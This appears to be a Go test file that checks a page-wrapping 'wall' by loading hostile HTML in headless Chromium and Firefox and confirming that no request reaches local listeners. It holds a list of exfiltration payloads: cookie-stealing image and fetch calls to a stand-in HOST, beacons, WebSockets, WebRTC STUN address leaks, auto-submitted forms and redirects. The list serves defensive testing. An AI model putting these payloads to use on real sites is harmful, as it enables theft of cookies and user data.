package page

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"
)

// way is one that a hostile page tries to reach somebody. HOST is where that one
// listens, and every way has a place of its own.
type way struct{ name, html string }

// loads try it while the page stays.
var loads = []way{
	{"picture", `<img src="http://HOST/">`},
	{"picture of a script", `<script>new Image().src="http://HOST/?"+document.cookie</script>`},
	{"style", `<link rel="stylesheet" href="http://HOST/">`},
	{"import", `<style>@import "http://HOST/";</style>`},
	{"background", `<div style="background:url(http://HOST/);width:9px;height:9px"></div>`},
	{"font", `<style>@font-face{font-family:x;src:url(http://HOST/)}</style><p style="font-family:x">x</p>`},
	{"script", `<script src="http://HOST/"></script>`},
	{"fetch", `<script>fetch("http://HOST/",{mode:"no-cors"}).catch(function(){})</script>`},
	{"beacon", `<script>navigator.sendBeacon("http://HOST/","x")</script>`},
	{"socket", `<script>new WebSocket("ws://HOST/")</script>`},
	{"events", `<script>new EventSource("http://HOST/")</script>`},
	{"frame", `<iframe src="http://HOST/"></iframe>`},
	{"frame of a script", `<script>var f=document.createElement("iframe");f.src="http://HOST/";document.documentElement.appendChild(f)</script>`},
	{"object", `<script>var o=document.createElement("object");o.data="http://HOST/";document.documentElement.appendChild(o)</script>`},
	{"video", `<video src="http://HOST/" preload="auto"></video>`},
	{"preload", `<script>var l=document.createElement("link");l.rel="preload";l.as="image";l.href="http://HOST/";document.head.appendChild(l)</script>`},
	{"prefetch", `<script>var l=document.createElement("link");l.rel="prefetch";l.href="http://HOST/";document.head.appendChild(l)</script>`},
	{"preconnect", `<script>var l=document.createElement("link");l.rel="preconnect";l.href="http://HOST/";document.head.appendChild(l)</script>`},
	{"module", `<script type="module">import("http://HOST/").catch(function(){})</script>`},
	{"worker", `<script>try{new Worker(URL.createObjectURL(new Blob(["fetch('http://HOST/',{mode:'no-cors'})"])))}catch(e){}</script>`},
	{"form", `<form id="f1" action="http://HOST/" target="x"><input name="a"></form><script>document.getElementById("f1").submit()</script>`},
	{"window", `<script>window.open("http://HOST/")</script>`},
	{"ping", `<a id="p1" href="#x" ping="http://HOST/">x</a><script>document.getElementById("p1").click()</script>`},
	{"script in a frame", `<script>var f=document.createElement("iframe");f.srcdoc="<script>new Image().src='http://HOST/'<\/script>";document.documentElement.appendChild(f)</script>`},
	{"calls", `<script>` + callOut + `</script>`},
	{"calls of a frame", `<script>if(window===parent.frames[0]||true){try{var f=document.createElement("iframe");document.documentElement.appendChild(f);var RTCPeerConnection=f.contentWindow.RTCPeerConnection;` + callOut + `}catch(e){}}</script>`},
	{"calls of its own copy", `<script>if(location.href=="about:srcdoc"&&window.name=="again"){` + callOut + `}else{var f=document.createElement("iframe");f.name="again";f.srcdoc="<script>"+document.currentScript.textContent+"<\/script>";document.documentElement.appendChild(f)}</script>`},
}

// callOut asks a server for its own address, as a video call does.
const callOut = `var c=new RTCPeerConnection({iceServers:[{urls:"stun:HOST"}]});c.createDataChannel("x");c.createOffer().then(function(o){return c.setLocalDescription(o)});`

// leaves go to another address, so each needs a page of its own.
var leaves = []way{
	{"go", `<script>location="http://HOST/?"+document.title</script>`},
	{"refresh", `<meta http-equiv="refresh" content="0;url=http://HOST/">`},
	{"refresh of a script", `<script>var m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url=http://HOST/";document.head.appendChild(m)</script>`},
	{"link", `<a id="l" href="http://HOST/">x</a><script>var l=document.getElementById("l");l.href="http://HOST/";l.click()</script>`},
	{"the window", `<script>top.location="http://HOST/"</script>`},
	{"own form", `<form id="f" action="http://HOST/"></form><script>document.getElementById("f").submit()</script>`},
}

// ear listens for one way, and remembers whether somebody came.
type ear struct {
	addr string
	mu   sync.Mutex
	came bool   // somebody reached it
	said string // the first line that came with that, if any
}

func (e *ear) heard() bool { e.mu.Lock(); defer e.mu.Unlock(); return e.came }
func (e *ear) hears()      { e.mu.Lock(); e.came = true; e.mu.Unlock() }

func listen(t *testing.T) *ear {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { l.Close() })
	e := &ear{addr: l.Addr().String()}
	go func() {
		for {
			c, err := l.Accept()
			if err != nil {
				return
			}
			e.hears()
			_ = c.SetReadDeadline(time.Now().Add(3 * time.Second))
			line, _ := bufio.NewReader(c).ReadString('\n')
			e.mu.Lock()
			e.said += line
			e.mu.Unlock()
			fmt.Fprint(c, "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n")
			c.Close()
		}
	}()
	u, err := net.ListenPacket("udp", e.addr)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { u.Close() })
	go func() {
		if _, _, err := u.ReadFrom(make([]byte, 1500)); err == nil {
			e.hears()
		}
	}()
	return e
}

type browser struct {
	name string
	args func(profile, file string) []string
}

var browsers = []browser{
	{"chromium", func(profile, file string) []string {
		return []string{"--headless", "--no-sandbox", "--disable-gpu", "--no-first-run", "--disable-popup-blocking", "--disable-background-networking", "--remote-debugging-port=0", "--user-data-dir=" + profile, "file://" + file}
	}},
	{"firefox", func(profile, file string) []string {
		return []string{"--headless", "--no-remote", "--profile", profile, "file://" + file}
	}},
}

// find returns the program of a browser, or "".
func (b browser) find() string {
	names := []string{b.name}
	if b.name == "chromium" {
		names = []string{"google-chrome", "chromium", "chromium-browser", "/opt/pw-browsers/chromium"}
	}
	for _, n := range names {
		if at, err := exec.LookPath(n); err == nil {
			return at
		}
	}
	return ""
}

// shows opens a file, and closes the browser again after a while, or once until is
// true.
func (b browser) shows(t *testing.T, at, file string, most time.Duration, until func() bool) {
	t.Helper()
	profile, err := os.MkdirTemp("", "wall")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(at, b.args(profile, file)...)
	cmd.Env = append(os.Environ(), "HOME="+profile)
	cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() {
		_ = syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL)
		_ = cmd.Wait()
		_ = os.RemoveAll(profile)
	}()
	for end := time.Now().Add(most); time.Now().Before(end) && !until(); {
		time.Sleep(100 * time.Millisecond)
	}
}

// Whatever a page tries, nobody hears of it. The same page without the wall is
// heard, or this would test nothing.
//
// Behind the wall it is tried twice: as Wrap makes it, and with nothing taken out
// of the page. Then a browser may call an address without a word, which is why
// Wrap takes out what could name one. But nothing may be asked or said.
func TestTheWallHolds(t *testing.T) {
	turns := make(chan bool, 4) // so many browsers at once
	for _, b := range browsers {
		t.Run(b.name, func(t *testing.T) {
			at := b.find()
			if at == "" {
				t.Skipf("no %s here. GitHub has both", b.name)
			}
			pages := [][]way{loads}
			for _, w := range leaves {
				pages = append(pages, []way{w})
			}
			for _, ways := range pages {
				t.Run(ways[0].name, func(t *testing.T) {
					t.Parallel()
					turns <- true
					defer func() { <-turns }()
					var took time.Duration
					// try opens it, and says who came.
					said := map[string]string{}
					try := func(wall string) map[string]bool {
						var body strings.Builder
						ears := map[string]*ear{}
						for _, w := range ways {
							ears[w.name] = listen(t)
							body.WriteString(strings.ReplaceAll(w.html, "HOST", ears[w.name].addr) + "\n")
						}
						page := []byte("<!DOCTYPE html><html><head><title>t</title></head><body><h1>Hello</h1>" + body.String() + "</body></html>")
						switch wall {
						case "whole":
							var err error
							if page, err = Wrap(page, About{Title: "t"}); err != nil {
								t.Fatal(err)
							}
						case "bare":
							page = around(string(page), About{Title: "t"})
						}
						file := filepath.Join(t.TempDir(), "p.html")
						if err := os.WriteFile(file, page, 0o600); err != nil {
							t.Fatal(err)
						}
						// Without the wall it says how long this browser takes here until a
						// page is open. Behind the wall it gets twice that, and more.
						most, begun := 2*took+4*time.Second, time.Now()
						if wall == "" {
							most = time.Minute
						}
						b.shows(t, at, file, most, func() bool {
							if wall != "" {
								return false
							}
							all := true
							for _, e := range ears {
								if !e.heard() {
									all = false
								} else if took == 0 {
									took = time.Since(begun)
								}
							}
							return all || took > 0 && time.Since(begun) > took+6*time.Second
						})
						time.Sleep(200 * time.Millisecond)
						came := map[string]bool{}
						for name, e := range ears {
							came[name] = e.heard()
							e.mu.Lock()
							said[name] = e.said
							e.mu.Unlock()
						}
						return came
					}
					open, shut := try(""), try("whole")
					try("bare")
					n := 0
					for _, w := range ways {
						if open[w.name] {
							n++
						} else {
							t.Logf("%s: not heard without the wall either", w.name)
						}
						if shut[w.name] {
							t.Errorf("%s: got through the wall", w.name)
						}
						if said[w.name] != "" {
							t.Errorf("%s: the bare wall let this through: %q", w.name, said[w.name])
						}
					}
					if n < (len(ways)+1)/2 {
						t.Errorf("only %d of %d ways work without the wall, so this proves little", n, len(ways))
					}
				})
			}
		})
	}
}
